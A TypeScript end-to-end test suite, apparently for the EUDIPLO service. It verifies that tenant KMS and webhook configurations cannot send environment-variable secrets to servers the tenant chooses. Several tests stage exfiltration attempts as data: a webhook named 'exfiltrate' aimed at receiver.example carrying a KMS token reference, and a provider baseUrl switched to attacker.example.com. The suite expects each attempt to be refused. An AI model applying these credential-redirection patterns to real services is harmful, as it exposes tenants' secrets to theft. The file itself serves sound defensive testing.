import { mkdtempSync, rmSync } from "node:fs";
import type { Server } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { INestApplication } from "@nestjs/common";
import { ConfigModule, ConfigService } from "@nestjs/config";
import { Test } from "@nestjs/testing";
import request from "supertest";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { AppModule } from "../../src/app.module.js";
import { Role } from "../../src/auth/roles/role.enum.js";
import { KeyChainType } from "../../src/crypto/key/dto/key-chain-create.dto.js";
import { KmsTenantConfigService } from "../../src/crypto/key/kms/kms-tenant-config.service.js";
import type { KmsConfig } from "../../src/crypto/key/schemas/kms-config.schema.js";
import { createAppValidationPipe } from "../../src/shared/common/zod/zod-schema.util.js";
import { mockKms, startKmsServer } from "../shared/http-kms-mock.js";
import { getToken } from "../utils.js";

/**
 * A tenant that writes its own KMS providers through the API chooses both the
 * secret reference of a credential and the server it is sent to. It may
 * name only the variables of its own namespace, those starting with
 * EUDIPLO_KMSREFS__, so it cannot send a secret of the instance or of
 * another tenant to a server of its choice. Within the tenant, only a client
 * that manages its secrets (`secrets:manage`) brings such a reference in:
 * the namespace also holds secrets that `kms:manage` alone must not get,
 * such as the variable a client's secret is read from.
 */
describe("Secret references in a tenant kms.json", () => {
    const tenantId = "kmsrefs";
    let app: INestApplication;
    let kmsServer: Server;
    let baseUrl: string;
    let configFolder: string;
    let authorization: string;
    const variables = {
        EUDIPLO_KMSREFS__KMS_TOKEN: "kms-bearer-from-env",
        EUDIPLO_KMSREFS__SECOND_TOKEN: "second-kms-bearer-from-env",
        // As an export names the secret of the tenant's admin client.
        EUDIPLO_KMSREFS__CLIENT_ADMIN_SECRET: "client-secret-do-not-send",
        OTHER_KMS_TOKEN: "not-granted-do-not-send",
    };
    const before = Object.fromEntries(
        Object.keys(variables).map((key) => [key, process.env[key]]),
    );

    const provider = (token: string) => ({
        id: "own-kms",
        type: "http",
        baseUrl,
        auth: { type: "bearer", token },
        algorithms: ["ES256"],
    });
    const putConfig = (token: string, url = baseUrl) =>
        request(app.getHttpServer())
            .put("/key-chain/providers/config")
            .set("Authorization", authorization)
            .send({
                defaultProvider: "own-db",
                providers: [
                    { id: "own-db", type: "db" },
                    { ...provider(token), baseUrl: url },
                ],
            });
    /** A token of the tenant's client with the helper's roles and `roles`. */
    const tokenWith = async (roles: Role[]) => {
        const config = app.get(ConfigService);
        return `Bearer ${await getToken(
            app,
            config.getOrThrow<string>("AUTH_CLIENT_ID"),
            config.getOrThrow<string>("AUTH_CLIENT_SECRET"),
            tenantId,
            roles,
        )}`;
    };
    const createKeyChain = () =>
        request(app.getHttpServer())
            .post("/key-chain")
            .set("Authorization", authorization)
            .send({
                type: KeyChainType.Standalone,
                usageType: "attestation",
                kmsProvider: "own-kms",
                description: "Key in the tenant's KMS",
            });

    beforeAll(async () => {
        ({ server: kmsServer, baseUrl } = await startKmsServer());
        // No secret policy.
        configFolder = mkdtempSync(join(tmpdir(), "eudiplo-kms-refs-"));
        Object.assign(process.env, variables);

        const moduleFixture = await Test.createTestingModule({
            imports: [
                ConfigModule.forRoot({
                    isGlobal: true,
                    load: [() => ({ CONFIG_FOLDER: configFolder })],
                }),
                AppModule,
            ],
        }).compile();
        app = moduleFixture.createNestApplication();
        app.useGlobalPipes(createAppValidationPipe());
        await app.init();

        const config = app.get(ConfigService);
        authorization = `Bearer ${await getToken(
            app,
            config.getOrThrow<string>("AUTH_CLIENT_ID"),
            config.getOrThrow<string>("AUTH_CLIENT_SECRET"),
            tenantId,
            [Role.TenantAdmin, Role.Keys],
        )}`;
    });

    afterAll(async () => {
        await app?.close();
        await new Promise<void>((resolve) => kmsServer?.close(() => resolve()));
        rmSync(configFolder, { recursive: true, force: true });
        for (const [key, value] of Object.entries(before)) {
            if (value === undefined) delete process.env[key];
            else process.env[key] = value;
        }
    });

    it("refuses a reference outside the tenant's namespace, and EUDIPLO's own settings", async () => {
        for (const name of ["OTHER_KMS_TOKEN", "AUTH_CLIENT_SECRET"]) {
            const response = await putConfig(`\${env:${name}}`).expect(400);
            expect(JSON.stringify(response.body)).toContain(
                "providers[1] ('own-kms').auth.token",
            );
            expect(JSON.stringify(response.body)).not.toContain(
                variables.OTHER_KMS_TOKEN,
            );
        }
    });

    it("sends the value of a reference to the tenant's own variable to its KMS, and shows the reference", async () => {
        const reference = "${env:EUDIPLO_KMSREFS__KMS_TOKEN}";
        const stored = await putConfig(reference).expect(200);
        expect(stored.body.tenantConfig.providers[1].auth.token).toBe(
            reference,
        );

        mockKms.lastAuthorization = undefined;
        await createKeyChain().expect(201);
        expect(mockKms.lastAuthorization).toBe(
            `Bearer ${variables.EUDIPLO_KMSREFS__KMS_TOKEN}`,
        );
    });

    it("keeps the reference to KMS credentials: a webhook endpoint may not name it", async () => {
        // A client that may only manage presentations must not get the
        // KMS credential, which only kms:manage may set, by sending it to
        // a server of its own as a webhook's API key.
        await putConfig("${env:EUDIPLO_KMSREFS__KMS_TOKEN}").expect(200);
        const config = app.get(ConfigService);
        const presentationsOnly = `Bearer ${await getToken(
            app,
            config.getOrThrow<string>("AUTH_CLIENT_ID"),
            config.getOrThrow<string>("AUTH_CLIENT_SECRET"),
            tenantId,
            [Role.Presentations],
        )}`;

        try {
            const response = await request(app.getHttpServer())
                .post("/issuer/webhook-endpoints")
                .set("Authorization", presentationsOnly)
                .send({
                    id: "exfiltrate",
                    name: "exfiltrate",
                    url: "https://receiver.example/hook",
                    auth: {
                        type: "apiKey",
                        config: {
                            headerName: "x-api-key",
                            value: "${env:EUDIPLO_KMSREFS__KMS_TOKEN}",
                        },
                    },
                })
                .expect(400);

            expect(JSON.stringify(response.body)).toContain(
                "auth.config.value",
            );
            // An outbound field names no reference of the tenant's own;
            // a secret over this source is kept from it too (KmsConfig).
            expect(JSON.stringify(response.body)).toContain(
                "only through a secret of the tenant",
            );
            expect(JSON.stringify(response.body)).not.toContain(
                variables.EUDIPLO_KMSREFS__KMS_TOKEN,
            );
        } finally {
            // A token with other roles for the tenant ends the earlier ones.
            authorization = `Bearer ${await getToken(
                app,
                config.getOrThrow<string>("AUTH_CLIENT_ID"),
                config.getOrThrow<string>("AUTH_CLIENT_SECRET"),
                tenantId,
                [Role.TenantAdmin, Role.Keys],
            )}`;
        }
    });

    it("does not let kms:manage without secrets:manage send a secret of the tenant's namespace to a server of its choice", async () => {
        // The variable a client's secret is read from lies in the tenant's
        // namespace, and the client chooses the provider's server (here the
        // mock KMS): without the refusal, the provider's health check would
        // carry the secret of a tenant:admin client to it.
        const stored = "${env:EUDIPLO_KMSREFS__KMS_TOKEN}";
        await putConfig(stored).expect(200);
        const refusal =
            "providers[1] ('own-kms').auth.token names one of the tenant's own secret references, which only a caller with the secrets:manage role brings into a KMS provider credential";
        try {
            // Neither role holds secrets:manage or tenant:admin. keys:export
            // includes kms:manage, with which the test goes on.
            for (const role of [Role.KeysExport, Role.Kms]) {
                authorization = await tokenWith([role]);
                mockKms.lastAuthorization = undefined;
                for (const reference of [
                    "${env:EUDIPLO_KMSREFS__CLIENT_ADMIN_SECRET}",
                    "${EUDIPLO_KMSREFS__CLIENT_ADMIN_SECRET}",
                ]) {
                    const response = await putConfig(reference).expect(400);
                    expect(response.body.message).toContain(refusal);
                    expect(response.body.message).toContain(
                        "lists KmsConfig:providers.*.auth.token in its uses",
                    );
                }
            }
            // Nor through a bundle, which only tenant:admin sends: the
            // import relies on it and does not check for secrets:manage.
            for (const route of [
                "/config-bundles/plan",
                `/config-bundles/import?planFingerprint=${"0".repeat(64)}`,
            ])
                await request(app.getHttpServer())
                    .post(route)
                    .set("Authorization", authorization)
                    .send({})
                    .expect(403);

            // The stored reference is kept, but not for another server.
            await putConfig(stored).expect(200);
            const moved = await putConfig(
                stored,
                "https://attacker.example.com",
            ).expect(400);
            expect(moved.body.message).toContain(
                "providers[1] ('own-kms').auth.token keeps a stored secret reference but baseUrl changes",
            );

            const health = await request(app.getHttpServer())
                .get("/key-chain/providers/health")
                .set("Authorization", authorization)
                .expect(200);
            // The health check reached the server, with the stored token.
            expect(mockKms.lastAuthorization).toBe(
                `Bearer ${variables.EUDIPLO_KMSREFS__KMS_TOKEN}`,
            );
            expect(JSON.stringify(health.body)).not.toContain(
                variables.EUDIPLO_KMSREFS__CLIENT_ADMIN_SECRET,
            );
            const kept = await request(app.getHttpServer())
                .get("/key-chain/providers/config")
                .set("Authorization", authorization)
                .expect(200);
            expect(kept.body.tenantConfig.providers[1]).toMatchObject({
                baseUrl,
                auth: { token: stored },
            });

            // secrets:manage decides where the tenant's secrets go.
            authorization = await tokenWith([Role.Kms, Role.Secrets]);
            const second = "${env:EUDIPLO_KMSREFS__SECOND_TOKEN}";
            const changed = await putConfig(second).expect(200);
            expect(changed.body.tenantConfig.providers[1].auth.token).toBe(
                second,
            );
        } finally {
            // A token with other roles for the tenant ends the earlier ones.
            authorization = await tokenWith([Role.TenantAdmin, Role.Keys]);
        }
    });

    it("refuses at use a reference outside the namespace that a file names", async () => {
        // The operator's folder kms.json is not checked like an API write,
        // so the policy is checked again when the credential is used.
        await app.get(KmsTenantConfigService).saveTenantConfig(
            tenantId,
            {
                providers: [
                    { id: "own-db", type: "db" },
                    provider("${env:OTHER_KMS_TOKEN}"),
                ],
            } as KmsConfig,
            { operator: true },
        );
        mockKms.lastAuthorization = undefined;

        const response = await createKeyChain();

        // A client error that names the provider, not the reference.
        expect(response.status).toBe(409);
        expect(response.body.message).toContain("KMS provider 'own-kms'");
        expect(JSON.stringify(response.body)).not.toContain("OTHER_KMS_TOKEN");
        expect(mockKms.lastAuthorization).toBeUndefined();
        // The provider's health says the same and names no reason either:
        // the route is also open to read-only roles.
        const health = await request(app.getHttpServer())
            .get("/key-chain/providers/health")
            .set("Authorization", authorization)
            .expect(200);
        const own = health.body.find(
            (entry: { providerId: string }) => entry.providerId === "own-kms",
        );
        expect(own).toMatchObject({
            ok: false,
            error: expect.stringContaining(
                "KMS provider 'own-kms' cannot be used",
            ),
        });
        expect(JSON.stringify(health.body)).not.toContain("OTHER_KMS_TOKEN");
        expect(own.error).not.toContain("no grant");
        expect(mockKms.lastAuthorization).toBeUndefined();
        expect(JSON.stringify(response.body)).not.toContain(
            variables.OTHER_KMS_TOKEN,
        );
    });
});
